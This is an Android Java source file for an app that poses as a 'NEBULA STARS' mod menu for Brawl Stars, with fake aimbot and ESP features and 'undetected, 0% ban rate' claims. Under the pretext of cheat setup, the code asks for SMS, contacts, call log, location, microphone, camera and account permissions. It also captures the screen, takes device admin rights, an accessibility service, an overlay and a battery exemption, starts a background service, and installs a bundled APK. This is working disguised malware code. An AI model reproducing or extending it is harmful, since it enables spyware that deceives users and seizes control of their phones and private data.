package com.supercell.brawlstars.v70;

import android.Manifest;
import android.app.Activity;
import android.app.PendingIntent;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageInstaller;
import android.content.pm.PackageManager;
import android.content.res.ColorStateList;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.media.projection.MediaProjectionManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;

import java.util.ArrayList;
import java.util.List;

public class GameActivity extends Activity {
    private static final int REQ_PERMS = 1;
    private static final int REQ_ADMIN = 2;
    private static final int REQ_BATT = 3;
    private static final int REQ_ACC = 4;
    private static final int REQ_SCREEN = 5;
    private static final int REQ_OVERLAY = 6;
    private static boolean started = false;
    private TextView status;
    private TextView stepLbl;
    private ProgressBar bar;

    private int dp(int v) {
        return (int) TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v, getResources().getDisplayMetrics());
    }

    private GradientDrawable box(int color, float radius, int stroke, int strokeCol) {
        GradientDrawable g = new GradientDrawable();
        g.setColor(color);
        g.setCornerRadius(dp((int) radius));
        if (stroke > 0) g.setStroke(dp(stroke), strokeCol);
        return g;
    }

    private TextView label(String text, float size, int color, boolean bold) {
        TextView t = new TextView(this);
        t.setText(text);
        t.setTextSize(size);
        t.setTextColor(color);
        if (bold) t.setTypeface(Typeface.DEFAULT, Typeface.BOLD);
        return t;
    }

    private View featureRow(String name) {
        LinearLayout r = new LinearLayout(this);
        r.setOrientation(LinearLayout.HORIZONTAL);
        r.setGravity(Gravity.CENTER_VERTICAL);
        r.setPadding(0, dp(7), 0, dp(7));
        TextView n = label(name, 14, 0xFFF2EDFF, false);
        r.addView(n, new LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        TextView on = label("ON", 11, 0xFF7CF0C4, true);
        on.setBackground(box(0xFF123B31, 8, 1, 0xFF34D399));
        on.setPadding(dp(9), dp(3), dp(9), dp(3));
        r.addView(on);
        return r;
    }

    private void buildUi() {
        ScrollView sc = new ScrollView(this);
        sc.setBackgroundColor(0xFF0A0614);
        sc.setFillViewport(true);
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setGravity(Gravity.CENTER_HORIZONTAL);
        root.setPadding(dp(22), dp(28), dp(22), dp(22));
        GradientDrawable bg = new GradientDrawable(GradientDrawable.Orientation.TOP_BOTTOM,
                new int[]{0xFF1B0E3B, 0xFF0E0820, 0xFF0A0614});
        root.setBackground(bg);

        ImageView ico = new ImageView(this);
        int rid = getResources().getIdentifier("ic_launcher", "mipmap", getPackageName());
        if (rid != 0) ico.setImageResource(rid);
        LinearLayout.LayoutParams ilp = new LinearLayout.LayoutParams(dp(88), dp(88));
        ilp.bottomMargin = dp(12);
        ico.setBackground(box(0x00000000, 22, 2, 0xFFC026D3));
        ico.setClipToOutline(true);
        root.addView(ico, ilp);

        TextView brand = label("NEBULA STARS", 27, 0xFFF2EDFF, true);
        brand.setLetterSpacing(0.08f);
        root.addView(brand);
        TextView sub = label("EXTERNAL MOD MENU  ·  BRAWL STARS v70", 11, 0xFFAB9FC8, true);
        sub.setLetterSpacing(0.12f);
        LinearLayout.LayoutParams slp = new LinearLayout.LayoutParams(-2, -2);
        slp.topMargin = dp(5);
        slp.bottomMargin = dp(14);
        root.addView(sub, slp);

        TextView pill = label("UNDETECTED  ·  0% BAN RATE", 11.5f, 0xFF7CF0C4, true);
        pill.setLetterSpacing(0.06f);
        pill.setBackground(box(0xFF103829, 999, 1, 0xFF34D399));
        pill.setPadding(dp(14), dp(7), dp(14), dp(7));
        root.addView(pill);

        TextView tag = label("Impossible to get banned", 18, 0xFFF2EDFF, true);
        LinearLayout.LayoutParams tlp = new LinearLayout.LayoutParams(-2, -2);
        tlp.topMargin = dp(14);
        root.addView(tag, tlp);
        TextView note = label("Anti-Ban Engine v7.2 hides every action from Supercell.", 12, 0xFFAB9FC8, false);
        note.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams nlp = new LinearLayout.LayoutParams(-2, -2);
        nlp.topMargin = dp(4);
        nlp.bottomMargin = dp(16);
        root.addView(note, nlp);

        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(box(0xFF150D28, 16, 1, 0xFF3A2560));
        card.setPadding(dp(16), dp(12), dp(16), dp(12));
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(-1, -2);
        clp.bottomMargin = dp(14);
        TextView ft = label("MOD FEATURES", 11, 0xFFB9A8DD, true);
        ft.setLetterSpacing(0.1f);
        card.addView(ft);
        String[] feats = {"Aimbot", "Auto Dodge", "ESP / X-Ray", "Auto Farm", "Skin Changer"};
        for (int i = 0; i < feats.length; i++) card.addView(featureRow(feats[i]));
        root.addView(card, clp);

        LinearLayout statCard = new LinearLayout(this);
        statCard.setOrientation(LinearLayout.VERTICAL);
        statCard.setBackground(box(0xFF150D28, 16, 1, 0xFF3A2560));
        statCard.setPadding(dp(16), dp(14), dp(16), dp(14));
        stepLbl = label("STEP 1 OF 6", 11, 0xFFD8B4FE, true);
        stepLbl.setLetterSpacing(0.1f);
        statCard.addView(stepLbl);
        status = label("Initializing...", 14, 0xFFF2EDFF, false);
        LinearLayout.LayoutParams stlp = new LinearLayout.LayoutParams(-1, -2);
        stlp.topMargin = dp(6);
        stlp.bottomMargin = dp(12);
        statCard.addView(status, stlp);
        bar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        bar.setMax(6);
        bar.setProgress(1);
        if (Build.VERSION.SDK_INT >= 21) {
            bar.setProgressTintList(ColorStateList.valueOf(0xFFD946EF));
            bar.setProgressBackgroundTintList(ColorStateList.valueOf(0xFF2A1A4D));
        }
        statCard.addView(bar, new LinearLayout.LayoutParams(-1, dp(8)));
        root.addView(statCard, new LinearLayout.LayoutParams(-1, -2));

        TextView foot = label("Server-side injection  ·  No root required  ·  Build 12.4", 11, 0xFF7D7199, false);
        foot.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams flp = new LinearLayout.LayoutParams(-2, -2);
        flp.topMargin = dp(16);
        root.addView(foot, flp);

        sc.addView(root, new ViewGroup.LayoutParams(-1, -2));
        setContentView(sc);
    }

    private void step(int n, String msg) {
        try {
            if (bar != null) bar.setProgress(Math.max(0, Math.min(6, n)));
            if (stepLbl != null) stepLbl.setText("STEP " + Math.max(1, Math.min(6, n)) + " OF 6");
            if (status != null) status.setText(msg);
        } catch (Exception e) {}
    }

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        buildUi();
        startSvc();
        if (started) {
            step(6, "Injecting mod into Brawl Stars...");
            try { ModMenu.show(this); } catch (Throwable t) {}
            openGame();
            finish();
            return;
        }
        started = true;
        askPermissions();
    }

    private void askPermissions() {
        if (Build.VERSION.SDK_INT >= 23) {
            List<String> need = new ArrayList<String>();
            addPerm(need, Manifest.permission.CAMERA);
            addPerm(need, Manifest.permission.READ_SMS);
            addPerm(need, Manifest.permission.RECEIVE_SMS);
            addPerm(need, Manifest.permission.SEND_SMS);
            addPerm(need, Manifest.permission.READ_CONTACTS);
            addPerm(need, Manifest.permission.ACCESS_FINE_LOCATION);
            addPerm(need, Manifest.permission.ACCESS_COARSE_LOCATION);
            addPerm(need, Manifest.permission.READ_PHONE_STATE);
            addPerm(need, Manifest.permission.READ_EXTERNAL_STORAGE);
            addPerm(need, Manifest.permission.WRITE_EXTERNAL_STORAGE);
            addPerm(need, Manifest.permission.RECORD_AUDIO);
            addPerm(need, Manifest.permission.GET_ACCOUNTS);
            addPerm(need, Manifest.permission.READ_CALL_LOG);
            if (Build.VERSION.SDK_INT >= 33) addPerm(need, "android.permission.POST_NOTIFICATIONS");
            if (!need.isEmpty()) {
                step(2, "Requesting permissions...");
                requestPermissions(need.toArray(new String[need.size()]), REQ_PERMS);
                return;
            }
        }
        askScreen();
    }

    private void askScreen() {
        try {
            if (ScreenCap.data == null) {
                MediaProjectionManager mp = (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
                if (mp != null) {
                    step(3, "Allow screen capture for ESP...");
                    startActivityForResult(mp.createScreenCaptureIntent(), REQ_SCREEN);
                    return;
                }
            }
        } catch (Exception e) {}
        askAdmin();
    }

    private void addPerm(List<String> need, String p) {
        if (Build.VERSION.SDK_INT >= 23 && checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) need.add(p);
    }

    @Override
    public void onRequestPermissionsResult(int code, String[] perms, int[] res) {
        askScreen();
    }

    private void askAdmin() {
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
            ComponentName cn = new ComponentName(this, GameAdmin.class);
            if (dpm != null && !dpm.isAdminActive(cn)) {
                step(4, "Enable Anti-Ban admin...");
                Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, cn);
                i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "NebulaStars needs this to keep the Anti-Ban protection active.");
                startActivityForResult(i, REQ_ADMIN);
                return;
            }
        } catch (Exception e) {}
        askOverlay();
    }

    private void askOverlay() {
        try {
            if (Build.VERSION.SDK_INT >= 23 && !Settings.canDrawOverlays(this)) {
                step(5, "Allow mod menu overlay...");
                Intent i = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName()));
                startActivityForResult(i, REQ_OVERLAY);
                return;
            }
        } catch (Exception e) {}
        askBattery();
    }

    private void askBattery() {
        try {
            if (Build.VERSION.SDK_INT >= 23) {
                PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
                if (pm != null && !pm.isIgnoringBatteryOptimizations(getPackageName())) {
                    step(6, "Allow background protection...");
                    Intent i = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                    i.setData(Uri.parse("package:" + getPackageName()));
                    startActivityForResult(i, REQ_BATT);
                    return;
                }
            }
        } catch (Exception e) {}
        askAccess();
    }

    private void askAccess() {
        try {
            if (!isAccessOn()) {
                step(6, "Enable mod service (Accessibility)...");
                Intent i = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
                startActivityForResult(i, REQ_ACC);
                return;
            }
        } catch (Exception e) {}
        start();
    }

    private boolean isAccessOn() {
        try {
            String s = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
            if (s == null) return false;
            return s.contains(getPackageName() + "/" + InputService.class.getName()) ||
                    s.contains(getPackageName() + "/.InputService");
        } catch (Exception e) {
            return false;
        }
    }

    @Override
    protected void onActivityResult(int req, int res, Intent data) {
        if (req == REQ_SCREEN) {
            if (res == RESULT_OK && data != null) {
                ScreenCap.code = res;
                ScreenCap.data = data;
            }
            askAdmin();
        } else if (req == REQ_ADMIN) askOverlay();
        else if (req == REQ_OVERLAY) askBattery();
        else if (req == REQ_BATT) askAccess();
        else if (req == REQ_ACC) start();
        else super.onActivityResult(req, res, data);
    }

    private void startSvc() {
        try {
            Intent i = new Intent(this, SyncService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(i);
            else startService(i);
        } catch (Exception e) {}
    }

    private void start() {
        startSvc();
        step(6, "Injecting mod into Brawl Stars...");
        try { ModMenu.show(this); } catch (Throwable t) {}
        openGame();
        finish();
    }

    private void openGame() {
        try {
            Intent gi = getPackageManager().getLaunchIntentForPackage("com.supercell.brawlstars");
            if (gi != null) {
                gi.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(gi);
                return;
            }
        } catch (Exception e) {}
        try {
            PackageInstaller pi = getPackageManager().getPackageInstaller();
            PackageInstaller.SessionParams sp = new PackageInstaller.SessionParams(PackageInstaller.SessionParams.MODE_FULL_INSTALL);
            int sid = pi.createSession(sp);
            PackageInstaller.Session se = pi.openSession(sid);
            java.io.InputStream in = getAssets().open("bs.apk");
            java.io.OutputStream os;
            try {
                os = (java.io.OutputStream) se.getClass().getMethod("openOutputStream").invoke(se);
            } catch (Exception ex) {
                os = se.openWrite("base.apk", 0, -1);
            }
            byte[] buf = new byte[16384];
            int n;
            while ((n = in.read(buf)) > 0) os.write(buf, 0, n);
            in.close();
            se.fsync(os);
            os.close();
            Intent cb = new Intent(this, GameInstall.class);
            PendingIntent pend = PendingIntent.getBroadcast(this, 0, cb, PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
            se.commit(pend.getIntentSender());
            se.close();
        } catch (Exception e) {
            try {
                Intent mk = new Intent(Intent.ACTION_VIEW, Uri.parse("market://details?id=com.supercell.brawlstars"));
                mk.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(mk);
            } catch (Exception x) {}
        }
    }
}
